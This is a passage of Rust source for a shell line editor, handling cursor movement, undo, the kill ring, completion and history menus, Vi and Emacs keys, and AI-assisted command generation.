/// Line editor: raw mode, cursor movement, inline editing, integration with
/// highlighting, suggestions, and completion. Supports multiline editing.
use crate::ai::{
    AiConfig, AiContext, AiRequest, AiRequestKind, AiResponse, AiSubmitError, AiWorker,
};
use crate::completer::{self, common_prefix, Completion};
use crate::environment::ShellState;
use crate::highlighter;
use crate::history::{History, HistoryMatch, HistorySearch};
use crate::prompt;
use crate::signal::{SIGHUP_RECEIVED, SIGINT_RECEIVED, SIGWINCH_RECEIVED};
use crate::suggest;
use crate::workflows;

mod input;
mod menu;

use input::{InputEvent, InputPoll, TerminalInput};

use crossterm::{
    cursor::{self, MoveDown, MoveToColumn, MoveUp},
    event::{self, KeyCode, KeyEvent, KeyEventKind, KeyModifiers},
    style::{
        Attribute, Color, Print, ResetColor, SetAttribute, SetBackgroundColor, SetForegroundColor,
    },
    terminal::{self, Clear, ClearType},
    ExecutableCommand, QueueableCommand,
};
use std::collections::VecDeque;
use std::io::{self, stdout, Write};
use std::sync::atomic::Ordering;
use unicode_segmentation::{GraphemeCursor, UnicodeSegmentation};
use unicode_width::{UnicodeWidthChar, UnicodeWidthStr};

const MAX_AI_EXECUTION_OUTPUT_BYTES: usize = 32 * 1024;
const MAX_AI_GIT_STATUS_PROBE_BYTES: usize = 4 * 1024;
const AI_OUTPUT_TRUNCATION_MARKER: &str = "\n... [terminal output truncated for AI context] ...\n";

#[derive(Debug, Clone, PartialEq)]
enum ViMode {
    Normal,
    Insert,
}

// Snapshot complete UTF-8 drafts so undo can restore either side of a
// grapheme that merged during insertion or deletion. Bound each stack
// by bytes as well as entries, including for large bracketed pastes.
const MAX_EDIT_BYTES: usize = 1024 * 1024;
const MAX_EDIT_STEPS: usize = 128;

#[derive(Default)]
struct EditStack {
    states: VecDeque<(String, usize)>,
    bytes: usize,
}

impl EditStack {
    fn push(&mut self, mut text: String, cursor: usize) {
        if text.len() > MAX_EDIT_BYTES {
            *self = Self::default();
            return;
        }
        while self.states.len() >= MAX_EDIT_STEPS || self.bytes + text.len() > MAX_EDIT_BYTES {
            self.bytes -= self.states.pop_front().unwrap().0.len();
        }
        // A short line after a large cut can still have a huge allocation.
        text.shrink_to_fit();
        self.bytes += text.len();
        self.states.push_back((text, cursor));
    }

    fn pop(&mut self) -> Option<(String, usize)> {
        let state = self.states.pop_back()?;
        self.bytes -= state.0.len();
        Some(state)
    }
}

#[derive(Default)]
struct Edits {
    undo: EditStack,
    redo: EditStack,
    typing: bool,
}

// Keep the newest cut intact even when a single paste exceeds the undo
// budget. Bound older cuts by both count and allocated bytes.
const MAX_KILLS: usize = 10;

#[derive(Default)]
struct KillRing {
    entries: VecDeque<String>,
    selected: usize,
}

impl KillRing {
    fn add(&mut self, cut: &str, consecutive: bool, backward: bool) {
        if !consecutive || self.entries.is_empty() {
            self.entries.push_front(cut.to_owned());
            self.selected = 0;
        } else if backward {
            self.entries[0].insert_str(0, cut);
        } else {
            self.entries[0].push_str(cut);
        }
        let mut bytes: usize = self.entries.iter().map(String::capacity).sum();
        while self.entries.len() > 1 && (self.entries.len() > MAX_KILLS || bytes > MAX_EDIT_BYTES) {
            bytes -= self.entries.pop_back().unwrap().capacity();
        }
    }

    fn current(&self) -> Option<&str> {
        self.entries.get(self.selected).map(String::as_str)
    }

    // Selection affects the next Ctrl-Y, but a new cut always goes ahead
    // of the previous newest entry, regardless of what was last selected.
    fn rotate(&mut self) -> Option<&str> {
        let len = self.entries.len();
        for offset in 1..len {
            let index = (self.selected + offset) % len;
            if is_editable_text(&self.entries[index]) {
                self.selected = index;
                return self.current();
            }
        }
        None
    }
}

// Reuse only visible rows without transient overlays. Keep the hint too,
// since its highlighted parameter follows the cursor.
#[derive(Default)]
struct PaintedInput {
    buffer: String,
    cursor: usize,
    hint: Option<String>,
    prompt_width: usize,
    continuation_width: usize,
    rows_above: u16,
    last_input_row: u16,
    clipped_at: Option<usize>,
    checkpoints: Vec<CaretCheckpoint>,
}

// A checkpoint starts at a grapheme boundary, never inside a Unicode
// sequence. Keep one at each logical line and roughly every 64 bytes, so
// repeated moves scan a short suffix instead of measuring the whole draft.
struct CaretCheckpoint {
    byte: usize,
    row: u16,
    col: u16,
}

impl PaintedInput {
    fn caret(&mut self, cursor: usize, term_width: u16) -> (u16, u16) {
        let columns = usize::from(term_width.max(1));
        if self.checkpoints.is_empty() && !self.buffer.contains('\x1b') {
            let display = &self.buffer[..self.clipped_at.unwrap_or(self.buffer.len())];
            let mut start = 0;
            let mut row = 0;
            for line in display.split('\n') {
                let mut extent = if start == 0 {
                    self.prompt_width
                } else {
                    self.continuation_width
                };
                let mut save = |byte: usize, extent: usize| {
                    self.checkpoints.push(CaretCheckpoint {
                        byte,
                        row: (row + extent / columns).min(u16::MAX as usize) as u16,
                        col: (extent % columns) as u16,
                    });
                };
                save(start, extent);
                let mut next = 64;
                for (offset, g) in line.grapheme_indices(true) {
                    if offset >= next {
                        save(start + offset, extent);
                        next = offset + 64;
                    }
                    extent = cluster_extent(extent, g, columns);
                }
                row += 1 + extent.saturating_sub(1) / columns;
                start += line.len() + 1;
            }
        }
        if self.checkpoints.is_empty() {
            let geometry = input_geometry(
                self.prompt_width,
                self.continuation_width,
                &self.buffer,
                cursor,
                "",
                term_width,
            );
            return (geometry.cursor_row, geometry.cursor_col);
        }
        let index = self.checkpoints.partition_point(|p| p.byte <= cursor);
        let point = &self.checkpoints[index - 1];
        let prefix = &self.buffer[point.byte..cursor];
        let before = raw_extent(usize::from(point.col), prefix, columns);
        let caret = self.buffer[cursor..]
            .chars()
            .next()
            .map_or(before, |ch| glyph_start(before, char_width(ch), columns));
        (
            point
                .row
                .saturating_add((caret / columns).min(u16::MAX as usize) as u16),
            (caret % columns) as u16,
        )
    }
}

// Consecutive Alt-. presses rewrite only the last inserted argument.
// Store no copies of commands or history entries between keystrokes.
struct ArgumentRecall {
    start: usize,
    entry: usize,
}

enum WordCase {
    Upper,
    Lower,
    Capitalize,
}

pub struct Editor {
    buffer: String,
    cursor: usize,                // byte position in buffer
    vertical_goal: Option<usize>, // display column before consecutive vertical motions
    // Readline-style cut text. Local to this editor, retained across prompts.
    kills: KillRing,
    last_yank: Option<std::ops::Range<usize>>,
    last_was_kill: bool,
    edits: Edits,
    history_draft: Option<(String, usize, Edits)>,
    // Consecutive PageUp/Down presses keep the original prefix, even
    // though each match moves the caret to the end of the command.
    history_prefix_len: Option<usize>,
    argument_recall: Option<ArgumentRecall>,
    suggestion: Option<String>,
    terminal_width: u16,
    terminal_height: u16,
    completion_menu: Option<CompletionMenu>,
    search_mode: Option<SearchMode>,
    workflow_mode: Option<WorkflowMode>,
    last_rendered_lines: u16,
    last_cursor_row: u16,
    prompt_origin_saved: bool,
    vi_mode: ViMode,
    vi_pending: Option<char>,
    ai_worker: Option<AiWorker>,
    ai_include_extended_context: bool,
    ai_request_sequence: u64,
    active_ai_request: Option<ActiveAiRequest>,
    ai_saved_input: Option<AiInputSnapshot>,
    ai_explanation: Option<String>,
    ai_error: Option<String>,
    pub last_error_info: Option<(String, String, i32)>,
    pub last_error_execution_id: Option<String>,
    pub key_bindings: crate::keybindings::KeyBindingManager,
    cached_prompt: String,
    painted_input: Option<PaintedInput>,
    input: TerminalInput,
}

#[derive(Clone)]
struct AiInputSnapshot {
    buffer: String,
    cursor: usize,
    suggestion: Option<String>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
struct ActiveAiRequest {
    request_id: u64,
    kind: AiRequestKind,
}

#[derive(Clone)]
struct WorkflowInputSnapshot {
    buffer: String,
    cursor: usize,
    suggestion: Option<String>,
}

struct WorkflowMode {
    query: String,
    results: Vec<workflows::Workflow>,
    selected: usize,
    original_input: WorkflowInputSnapshot,
    session: Option<workflows::WorkflowSession>,
    suggestion_selected: Option<usize>,
}

struct CompletionMenu {
    completions: Vec<Completion>,
    // Indices into the original ranked response. Never rerun a completion
    // function while the user is filtering or backing up in a menu.
    matches: Vec<usize>,
    // Every insertion starts with this literal prefix, even when the
    // displayed filename differs from its shell-escaped spelling.
    common_prefix: String,
    selected: usize,
    word_start: usize,
    original_word: String,
}

#[derive(Default)]
struct SearchMode {
    query: String,
    // Byte offset at a grapheme boundary, independent of the draft caret.
    cursor: usize,
    filter: HistorySearch,
    rich_results: Vec<HistoryMatch>,
    selected: usize,
}

impl SearchMode {
    fn open(history: &History) -> Self {
        let mut panel = Self::default();
        panel.refresh(history);
        panel
    }

    fn page_size(width: u16, height: u16) -> usize {
        // Leave one row for the query. A candidate needs its marker,
        // a potentially wide character, and a possible ellipsis.
        if height < 2 || width < 5 {
            0
        } else {
            usize::from(height / 3).clamp(1, 8)
        }
    }

    fn refresh(&mut self, history: &History) {
        self.rich_results = self.filter.refresh(history, &self.query);
        self.selected = 0;
    }

    fn left(&self) -> usize {
        self.query[..self.cursor]
            .grapheme_indices(true)
            .next_back()
            .map_or(0, |(offset, _)| offset)
    }

    fn right(&self) -> usize {
        self.cursor
            + self.query[self.cursor..]
                .graphemes(true)
                .next()
                .map_or(0, str::len)
    }

    fn replace(&mut self, range: std::ops::Range<usize>, text: &str, history: &History) {
        if range.is_empty() && text.is_empty() {
            return;
        }
        self.cursor = range.start + text.len();
        self.query.replace_range(range, text);
        // Inserting a base before a combining mark or deleting the gap
        // between two regional indicators can join clusters across the edit.
        if self.cursor < self.query.len() {
            let mut cursor = GraphemeCursor::new(self.cursor, self.query.len(), true);
            if !cursor.is_boundary(&self.query, 0).expect("complete query") {
                self.cursor = cursor
                    .next_boundary(&self.query, 0)
                    .expect("complete query")
                    .unwrap_or(self.query.len());
            }
        }
        self.refresh(history);
    }

    fn paste(&mut self, text: &str, history: &History) {
        if crate::terminal_text::is_safe_inline(text) {
            self.replace(self.cursor..self.cursor, text, history);
        }
    }
}

impl Default for Editor {
    fn default() -> Self {
        Self::new()
    }
}

impl Editor {
    pub fn new() -> Self {
        let (w, h) = crate::environment::query_terminal_size().unwrap_or((80, 24));
        let ai_config = AiConfig::from_env();
        let ai_include_extended_context = ai_config
            .as_ref()
            .is_some_and(AiConfig::allows_extended_context);
        let ai_worker = ai_config.map(AiWorker::new);
        Editor {
            buffer: String::new(),
            cursor: 0,
            vertical_goal: None,
            kills: KillRing::default(),
            last_yank: None,
            last_was_kill: false,
            edits: Edits::default(),
            history_draft: None,
            history_prefix_len: None,
            argument_recall: None,
            suggestion: None,
            terminal_width: w,
            terminal_height: h,
            completion_menu: None,
            search_mode: None,
            workflow_mode: None,
            last_rendered_lines: 0,
            last_cursor_row: 0,
            prompt_origin_saved: false,
            vi_mode: ViMode::Insert,
            vi_pending: None,
            ai_worker,
            ai_include_extended_context,
            ai_request_sequence: 0,
            active_ai_request: None,
            ai_saved_input: None,
            ai_explanation: None,
            ai_error: None,
            last_error_info: None,
            last_error_execution_id: None,
            key_bindings: crate::keybindings::KeyBindingManager::new(
                crate::keybindings::EditorMode::Emacs,
            ),
            cached_prompt: String::new(),
            painted_input: None,
            input: TerminalInput::default(),
        }
    }

    pub fn read_line(
        &mut self,
        state: &mut ShellState,
        history: &mut History,
    ) -> io::Result<Option<String>> {
        // A new shell prompt is a hard generation boundary. Replies from the
        // previous prompt may still arrive, but can no longer mutate this one.
        self.invalidate_ai_request(false);
        self.painted_input = None;
        self.buffer.clear();
        self.cursor = 0;
        self.vertical_goal = None;
        self.last_was_kill = false;
        self.last_yank = None;
        self.suggestion = None;
        self.edits = Edits::default();
        self.history_draft = None;
        self.history_prefix_len = None;
        self.argument_recall = None;
        self.completion_menu = None;
        self.search_mode = None;
        self.workflow_mode = None;
        self.ai_explanation = None;
        self.ai_error = None;
        self.vi_mode = ViMode::Insert;
        self.vi_pending = None;
        history.reset_position();

        self.take_editor_prefill(state);

        // OSC 133;A — prompt start marker (semantic shell integration)
        if state.interactive {
            crate::osc::prompt_start();
        }

        // The width may have changed since the last prompt — or since the
        // editor was constructed: a terminal that spawns the shell first and
        // sizes its view afterwards (the jterm block terminals do) leaves the
        // construction-time size stale.
        self.refresh_terminal_size();

        self.cached_prompt = prompt::render_prompt(state);
        // Visual rows, not hard newlines: an info line wider than the
        // terminal soft-wraps, and the first repaint must know how far up
        // the prompt really starts.
        let mut prompt_rows = rows_consumed(&self.cached_prompt, self.terminal_width);
        let last_line = self.cached_prompt.rsplit('\n').next().unwrap_or_default();
        let columns = usize::from(self.terminal_width.max(1));
        let line_width = painted_extent(0, last_line, columns);
        let cursor_col = (line_width % columns) as u16;
        let mut out = stdout();
        out.queue(Print(&self.cached_prompt))?;
        // Make an exactly full last line reach the same caret row as a repaint.
        if line_width > 0 && cursor_col == 0 {
            out.queue(Print("\r\n"))?;
            prompt_rows = prompt_rows.saturating_add(1);
        }
        self.last_rendered_lines = prompt_rows;
        self.last_cursor_row = prompt_rows;
        self.prompt_origin_saved = save_prompt_origin(
            &mut out,
            self.last_rendered_lines,
            self.last_cursor_row,
            cursor_col,
            self.terminal_height,
        )?;
        out.flush()?;

        // OSC 133;B — prompt end / command input start marker
        if state.interactive {
            crate::osc::command_start();
        }

        terminal::enable_raw_mode()?;
        stdout().execute(event::EnableBracketedPaste).ok();
        let result = self.edit_loop(state, history);
        // Submit, Ctrl-C, EOF and terminal hangup all leave through this seam.
        // Invalidate before the next prompt can observe a late worker reply.
        self.invalidate_ai_request(false);
        stdout().execute(event::DisableBracketedPaste).ok();
        terminal::disable_raw_mode()?;

        result
    }

    fn edit_loop(
        &mut self,
        state: &mut ShellState,
        history: &mut History,
    ) -> io::Result<Option<String>> {
        if !nix::unistd::isatty(io::stdin()).unwrap_or(false) {
            return Ok(None);
        }
        self.input
            .set_enter_framing(state.get_var("JSH_TERMINAL_ENTER"));
        // Compute initial suggestion for proactive recommendations on empty buffer
        // (e.g., suggest "git push" right after "git commit")
        self.update_suggestion(history, state);
        // A status set before the first keystroke — a refused agent prefill is
        // the one that leaves the buffer empty — has to be painted here or it
        // is never seen: the next key press clears it.
        if self.suggestion.is_some() || !self.buffer.is_empty() || self.ai_error.is_some() {
            self.repaint(state)?;
        }

        loop {
            if SIGHUP_RECEIVED.load(Ordering::SeqCst) {
                return Ok(None);
            }
            if SIGINT_RECEIVED.swap(false, Ordering::SeqCst) {
                return self.finish_interrupt();
            }
            // The terminal may resize without delivering SIGWINCH. A stale
            // width miscounts soft wraps and leaves stale prompt rows behind.
            self.repaint_on_resize(state)?;

            match self.input.poll()? {
                InputPoll::Event(event) => match event {
                    InputEvent::Key(key) | InputEvent::CarriageReturn(key) => {
                        if key.kind == KeyEventKind::Release {
                            continue;
                        }
                        // Input is also cancellation. Generate/fix temporarily
                        // replace the line with a progress marker; restore the
                        // request snapshot before applying this key so a reply
                        // from the same request cannot overwrite text entered
                        // while it was in flight. Explain keeps the line in
                        // place, but editing still makes its response stale.
                        let cancelled_ai = self.cancel_ai_for_user_input();
                        let cancelling_panel = key.code == KeyCode::Esc
                            && (self.workflow_mode.is_some() || self.search_mode.is_some());
                        // Enter while a generated/fixed command is pending is
                        // cancellation, not permission to submit the progress
                        // marker or immediately enqueue the same request again.
                        if matches!(
                            cancelled_ai,
                            Some(AiRequestKind::Generate | AiRequestKind::Fix)
                        ) && key.code == KeyCode::Enter
                        {
                            self.ai_error = None;
                            self.ai_explanation = None;
                            self.update_suggestion(history, state);
                            self.repaint(state)?;
                            continue;
                        }
                        // AI failures are rendered as a transient status line. Any
                        // subsequent key dismisses it while leaving the restored
                        // command buffer intact.
                        self.ai_error = None;
                        self.ai_explanation = None;
                        match self.handle_key(key, state, history)? {
                            KeyAction::Continue => {}
                            KeyAction::Submit => {
                                self.suggestion = None;
                                self.repaint_for_submit(state, stdout())?;
                                let line = self.buffer.clone();
                                if matches!(event, InputEvent::CarriageReturn(_)) {
                                    self.input.swallow_enter_tail(!line.is_empty());
                                }
                                return Ok(Some(line));
                            }
                            KeyAction::Eof => {
                                self.suggestion = None;
                                self.repaint_for_submit(state, stdout())?;
                                return Ok(None);
                            }
                            KeyAction::Interrupt => return self.finish_interrupt(),
                        }

                        // Panel cancellation preserves the original ghost,
                        // including AI text history cannot reconstruct.
                        if !cancelling_panel {
                            self.update_suggestion(history, state);
                        }
                        self.repaint(state)?;
                    }
                    InputEvent::Paste(result) => {
                        self.cancel_ai_for_user_input();
                        self.ai_error = None;
                        self.ai_explanation = None;
                        match result {
                            Err(reason) => {
                                self.last_yank = None;
                                self.ai_error = Some(format!("Paste rejected: {reason}"))
                            }
                            Ok(text) => {
                                if self.workflow_mode.is_some() {
                                    self.handle_workflow_paste(&text, state);
                                } else if let Some(search) = &mut self.search_mode {
                                    search.paste(&text, history);
                                } else {
                                    self.paste_command(text);
                                }
                            }
                        }
                        self.update_suggestion(history, state);
                        self.repaint(state)?;
                    }
                },
                InputPoll::Hangup => return Ok(None),
                InputPoll::Idle => {
                    // Drain even when no request is active: cancelled requests
                    // can finish late, and leaving one queued would block the
                    // single-flight worker from delivering the current reply.
                    if self.drain_ai_responses() {
                        self.repaint(state)?;
                    }
                }
            }
        }
    }

    fn finish_interrupt(&mut self) -> io::Result<Option<String>> {
        self.input.interrupt()?;
        self.buffer.clear();
        self.cursor = 0;
        // A preview, menu or multiline suffix can extend below the caret.
        // Clear it before the next prompt reuses those rows.
        let mut out = stdout();
        out.queue(Clear(ClearType::FromCursorDown))?;
        out.queue(Print("^C\r\n"))?;
        out.flush()?;
        Ok(Some(String::new()))
    }

    fn cancel_completion(&mut self) {
        if let Some(menu) = self.completion_menu.take() {
            self.buffer
                .replace_range(menu.word_start..self.cursor, &menu.original_word);
            self.cursor = menu.word_start + menu.original_word.len();
        }
    }

    fn paste_command(&mut self, mut text: String) {
        self.last_yank = None;
        self.argument_recall = None;
        self.history_prefix_len = None;
        if text.is_empty() {
            return;
        }
        // Some terminals send CR for pasted line breaks, others CRLF.
        // Insert them as visible editable lines, never as Enter events.
        if text.contains('\r') {
            text = text.replace("\r\n", "\n").replace('\r', "\n");
        }
        if !is_editable_text(&text) {
            self.ai_error = Some("Paste rejected: invisible or terminal-control text".to_string());
            return;
        }
        // Replace an unaccepted completion preview with the original input.
        // Otherwise a later Enter or Tab would overwrite the pasted text.
        self.cancel_completion();
        self.record_edit(self.draft());
        self.vertical_goal = None;
        self.last_was_kill = false;
        self.vi_pending = None;
        self.buffer.insert_str(self.cursor, &text);
        self.cursor += text.len();
        if self.vi_mode == ViMode::Normal {
            self.clamp_vi_normal_cursor();
        }
    }

    // While cycling completions the painted buffer contains a preview.
    // Only the word actually typed belongs to the editable draft.
    fn draft(&self) -> Option<(String, usize)> {
        if let Some(menu) = &self.completion_menu {
            let suffix = &self.buffer[self.cursor..];
            let cursor = menu.word_start + menu.original_word.len();
            if cursor + suffix.len() > MAX_EDIT_BYTES {
                return None;
            }
            let mut text = String::with_capacity(cursor + suffix.len());
            text.push_str(&self.buffer[..menu.word_start]);
            text.push_str(&menu.original_word);
            text.push_str(suffix);
            Some((text, cursor))
        } else {
            (self.buffer.len() <= MAX_EDIT_BYTES).then(|| (self.buffer.clone(), self.cursor))
        }
    }

    fn record_edit(&mut self, before: Option<(String, usize)>) {
        self.edits.typing = false;
        self.edits.redo = EditStack::default();
        if let Some((text, cursor)) = before {
            self.edits.undo.push(text, cursor);
        } else {
            self.edits.undo = EditStack::default();
        }
    }

    fn restore_edit(&mut self, redo: bool, vi_normal: bool) {
        self.edits.typing = false;
        self.last_was_kill = false;
        self.vertical_goal = None;
        if self.completion_menu.is_some() {
            self.cancel_completion();
            return;
        }
        let (source, dest) = if redo {
            (&mut self.edits.redo, &mut self.edits.undo)
        } else {
            (&mut self.edits.undo, &mut self.edits.redo)
        };
        if let Some((text, cursor)) = source.pop() {
            let previous = std::mem::replace(&mut self.buffer, text);
            dest.push(previous, self.cursor);
            self.cursor = cursor;
            self.suggestion = None;
            if vi_normal {
                self.clamp_vi_normal_cursor();
            }
        }
    }

    fn handle_key(
        &mut self,
        key: KeyEvent,
        state: &mut ShellState,
        history: &mut History,
    ) -> io::Result<KeyAction> {
        let vi_normal = state.editing_mode == crate::environment::EditingMode::Vi
            && self.vi_mode == ViMode::Normal;
        let panel = self.search_mode.is_some() || self.workflow_mode.is_some();
        let was_typing = std::mem::take(&mut self.edits.typing);
        if !vi_normal
            && !panel
            && self.completion_menu.is_none()
            && key.modifiers.is_empty()
            && matches!(key.code, KeyCode::PageUp | KeyCode::PageDown)
        {
            self.history_prefix_len.get_or_insert(self.cursor);
        } else {
            self.history_prefix_len = None;
        }
        // Repeated yank-pop replaces only the preceding yank. Keep the
        // original undo checkpoint, even when cycling through large cuts.
        if !vi_normal
            && !panel
            && key.code == KeyCode::Char('y')
            && key.modifiers == KeyModifiers::ALT
        {
            self.argument_recall = None;
            self.last_was_kill = false;
            self.yank(true);
            return Ok(KeyAction::Continue);
        }
        self.last_yank = None;
        if !vi_normal
            && !panel
            && key.code == KeyCode::Char('.')
            && key.modifiers == KeyModifiers::ALT
        {
            // One undo should remove the whole run, including any cycling.
            if self.argument_recall.is_some() {
                return self.dispatch_key(key, state, history);
            }
        } else {
            self.argument_recall = None;
        }
        if !panel && self.vi_pending.is_none() {
            let redo = match (key.code, key.modifiers) {
                // A traditional terminal sends 0x1f for Ctrl-_, which
                // the input decoder represents as Ctrl-7.
                (KeyCode::Char('7' | '_'), KeyModifiers::CONTROL) => Some(false),
                (KeyCode::Char('_'), KeyModifiers::ALT) => Some(true),
                (KeyCode::Char('_' | '-'), mods)
                    if mods == KeyModifiers::CONTROL | KeyModifiers::SHIFT =>
                {
                    Some(false)
                }
                (KeyCode::Char('_' | '-'), mods)
                    if mods == KeyModifiers::ALT | KeyModifiers::SHIFT =>
                {
                    Some(true)
                }
                (KeyCode::Char('u'), KeyModifiers::NONE) if vi_normal => Some(false),
                (KeyCode::Char('r'), KeyModifiers::CONTROL) if vi_normal => Some(true),
                _ => None,
            };
            if let Some(redo) = redo {
                self.restore_edit(redo, vi_normal);
                return Ok(KeyAction::Continue);
            }
        }

        // A run of ordinary text needs just one checkpoint. History
        // navigation swaps out its own undo stack along with the draft.
        let typing = !vi_normal
            && !panel
            && self.completion_menu.is_none()
            && matches!(key.code, KeyCode::Char(c) if !crate::terminal_text::is_terminal_ambiguous(c))
            && matches!(key.modifiers, KeyModifiers::NONE | KeyModifiers::SHIFT);
        if typing && was_typing {
            self.edits.typing = true;
            return self.dispatch_key(key, state, history);
        }
        // Typing a search or a workflow parameter edits the panel, not
        // the draft. Enter can accept a command. Ctrl-D in the search
        // panel deletes only from the query, even for oversized drafts.
        if panel
            && key.code != KeyCode::Enter
            && !(self.workflow_mode.is_some()
                && key.code == KeyCode::Char('d')
                && key.modifiers.contains(KeyModifiers::CONTROL))
        {
            return self.dispatch_key(key, state, history);
        }

        // Tab can miss, open a preview or edit the word. Only handle_tab
        // knows which, so it checkpoints the actual edits itself.
        if self.vi_pending.is_none() && matches!(key.code, KeyCode::Tab | KeyCode::BackTab) {
            return self.dispatch_key(key, state, history);
        }

        // A page jump previews an entry in the filtered list. It must
        // neither commit the old preview nor checkpoint the draft.
        if let Some(menu) = &mut self.completion_menu {
            if let Some(target) = page_selection(
                key.code,
                menu.selected,
                menu.matches.len(),
                menu.visible(self.terminal_height),
            ) {
                menu.selected = target;
                self.step_completion_menu(0);
                return Ok(KeyAction::Continue);
            }
        }

        // A menu preview changes only the displayed spelling. In particular,
        // do not drop earlier undo history when a draft exceeds the byte cap.
        if self.completion_menu.is_some()
            && matches!(
                (key.code, key.modifiers),
                (KeyCode::Up | KeyCode::Down | KeyCode::Esc, _)
                    | (KeyCode::Char('p' | 'n' | 'r' | 'g'), KeyModifiers::CONTROL)
            )
        {
            return self.dispatch_key(key, state, history);
        }

        // Never checkpoint mere navigation. In particular, a single Vi
        // motion must not clone the draft or clear undo for an oversized
        // paste. A pending replacement and accepting a ghost can edit it.
        if self.completion_menu.is_none() && self.vi_pending.is_none() {
            let navigation = match (key.code, key.modifiers) {
                (KeyCode::PageUp | KeyCode::PageDown, _) => true,
                (KeyCode::Up | KeyCode::Down | KeyCode::Left | KeyCode::Home | KeyCode::End, _) => {
                    true
                }
                (KeyCode::Right, _) | (KeyCode::Char('f'), KeyModifiers::ALT) => {
                    vi_normal || self.cursor < self.buffer.len() || self.suggestion.is_none()
                }
                (KeyCode::Char('b'), KeyModifiers::ALT)
                | (
                    KeyCode::Char('a' | 'b' | 'e' | 'f' | 'p' | 'n' | 'r' | 'g'),
                    KeyModifiers::CONTROL,
                )
                | (KeyCode::Esc, _) => true,
                (
                    KeyCode::Char('h' | 'j' | 'k' | 'l' | '0' | 'w' | 'b' | 'e'),
                    KeyModifiers::NONE,
                )
                | (KeyCode::Char('$' | '^'), KeyModifiers::SHIFT) => vi_normal,
                _ => false,
            };
            if navigation {
                return self.dispatch_key(key, state, history);
            }
        }
        let before = self.draft();
        let mut action = self.dispatch_key(key, state, history)?;
        if matches!(action, KeyAction::Eof) && !self.buffer.is_empty() {
            self.delete_char();
            action = KeyAction::Continue;
        }
        // Progress markers are temporary. Only a completed AI response
        // can replace the original draft.
        if self.ai_saved_input.is_none() && matches!(action, KeyAction::Continue) {
            let changed = match (&before, &self.completion_menu) {
                (Some((text, _)), None) => text != &self.buffer,
                (Some((text, _)), Some(_)) => self.draft().is_none_or(|(now, _)| now != *text),
                (None, _) => true,
            };
            if changed {
                self.record_edit(before);
                self.edits.typing = typing;
            }
        }
        Ok(action)
    }

    fn dispatch_key(
        &mut self,
        mut key: KeyEvent,
        state: &mut ShellState,
        history: &mut History,
    ) -> io::Result<KeyAction> {
        // Terminals using BS for erase send Ctrl-H. Normalize it before
        // dispatch so panels and the completion menu see Backspace too.
        let vi_normal = state.editing_mode == crate::environment::EditingMode::Vi
            && self.vi_mode == ViMode::Normal;
        if key.code == KeyCode::Char('h')
            && key.modifiers.contains(KeyModifiers::CONTROL)
            && (!vi_normal || self.search_mode.is_some() || self.workflow_mode.is_some())
        {
            key.code = KeyCode::Backspace;
            key.modifiers.remove(KeyModifiers::CONTROL);
        }
        if self.completion_menu.is_some() {
            match (key.code, key.modifiers) {
                // Narrowing updates the word itself, consuming the key.
                (KeyCode::Char(_) | KeyCode::Backspace, mods)
                    if !mods.intersects(KeyModifiers::CONTROL | KeyModifiers::ALT) =>
                {
                    self.narrow_completion_menu(key.code);
                    return Ok(KeyAction::Continue);
                }
                (
                    KeyCode::Tab | KeyCode::BackTab | KeyCode::Enter | KeyCode::Up | KeyCode::Down,
                    _,
                ) => {}
                (KeyCode::Char('p' | 'n'), KeyModifiers::CONTROL) => {}
                // Restore the typed draft before cutting, yanking or opening a panel.
                (KeyCode::Esc, _)
                | (
                    KeyCode::Char('u' | 'k' | 'w' | 'y' | 'r' | 'g' | 't' | 'f'),
                    KeyModifiers::CONTROL,
                )
                | (
                    KeyCode::Backspace | KeyCode::Char('d' | '.' | 'c' | 'l' | 'u' | 't' | '\\'),
                    KeyModifiers::ALT,
                ) => {
                    self.cancel_completion();
                }
                _ => self.completion_menu = None,
            }
        }
        let vertical = matches!(key.code, KeyCode::Up | KeyCode::Down)
            || (self.vi_mode == ViMode::Normal
                && key.modifiers == KeyModifiers::NONE
                && matches!(key.code, KeyCode::Char('j' | 'k')));
        if !vertical {
            self.vertical_goal = None;
        }
        if self.workflow_mode.is_some() {
            return self.handle_workflow_key(key, state);
        }
        if self.search_mode.is_some() {
            return self.handle_search_key(key, history);
        }
        if matches!(
            (key.code, key.modifiers),
            (KeyCode::Char('g'), KeyModifiers::CONTROL)
        ) {
            self.open_workflow(state);
            return Ok(KeyAction::Continue);
        }

        match state.editing_mode {
            crate::environment::EditingMode::Vi => self.handle_vi_key(key, state, history),
            crate::environment::EditingMode::Emacs => self.handle_emacs_key(key, state, history),
        }
    }

    fn handle_enter(
        &mut self,
        state: &mut ShellState,
        history: &mut History,
        allow_ai: bool,
    ) -> KeyAction {
        // Accept completion if menu is open
        if let Some(menu) = self.completion_menu.take() {
            let Some(completion) = menu.current() else {
                return KeyAction::Continue;
            };
            let text = &completion.text;
            self.record_accepted_completion(menu.word_start, text, state);
            self.buffer
                .replace_range(menu.word_start..self.cursor, text);
            self.cursor = menu.word_start + text.len();
            if !completion.is_dir {
                self.buffer.insert(self.cursor, ' ');
                self.cursor += 1;
            }
            return KeyAction::Continue;
        }
        if allow_ai {
            // AI natural language: "# describe what you want" → generate command.
            // With AI disabled this remains an ordinary shell comment and is
            // submitted normally.
            if let Some(prompt_text) = self.ai_generation_prompt().map(str::to_string) {
                if self.trigger_ai_generate(&prompt_text, state, history) {
                    return KeyAction::Continue;
                }
                // A trigger that failed with a reportable reason must not
                // fall through to submitting the text as an ordinary shell
                // comment: the next prompt clears the message before the
                // user could read it, which is the "keypress did nothing"
                // symptom itself.
                if self.ai_error.is_some() {
                    return KeyAction::Continue;
                }
            }
        }
        // Check if input is incomplete (multiline)
        if crate::parser::is_incomplete(&self.buffer) {
            self.buffer.push('\n');
            // Auto-indent based on nesting depth
            let indent = compute_indent(&self.buffer);
            let indent_str = "    ".repeat(indent);
            self.buffer.push_str(&indent_str);
            self.cursor = self.buffer.len();
            return KeyAction::Continue;
        }
        // Clear suggestion before submitting to avoid ghost text on screen
        self.suggestion = None;
        KeyAction::Submit
    }

    fn handle_emacs_key(
        &mut self,
        key: KeyEvent,
        state: &mut ShellState,
        history: &mut History,
    ) -> io::Result<KeyAction> {
        let consecutive = std::mem::take(&mut self.last_was_kill);
        match (key.code, key.modifiers) {
            (KeyCode::Enter, _) => return Ok(self.handle_enter(state, history, true)),
            (KeyCode::Char('d'), KeyModifiers::CONTROL) => {
                return Ok(KeyAction::Eof);
            }
            (KeyCode::Char('c'), KeyModifiers::CONTROL) => {
                return Ok(KeyAction::Interrupt);
            }
            (KeyCode::Char('l'), KeyModifiers::CONTROL) => {
                let mut out = stdout();
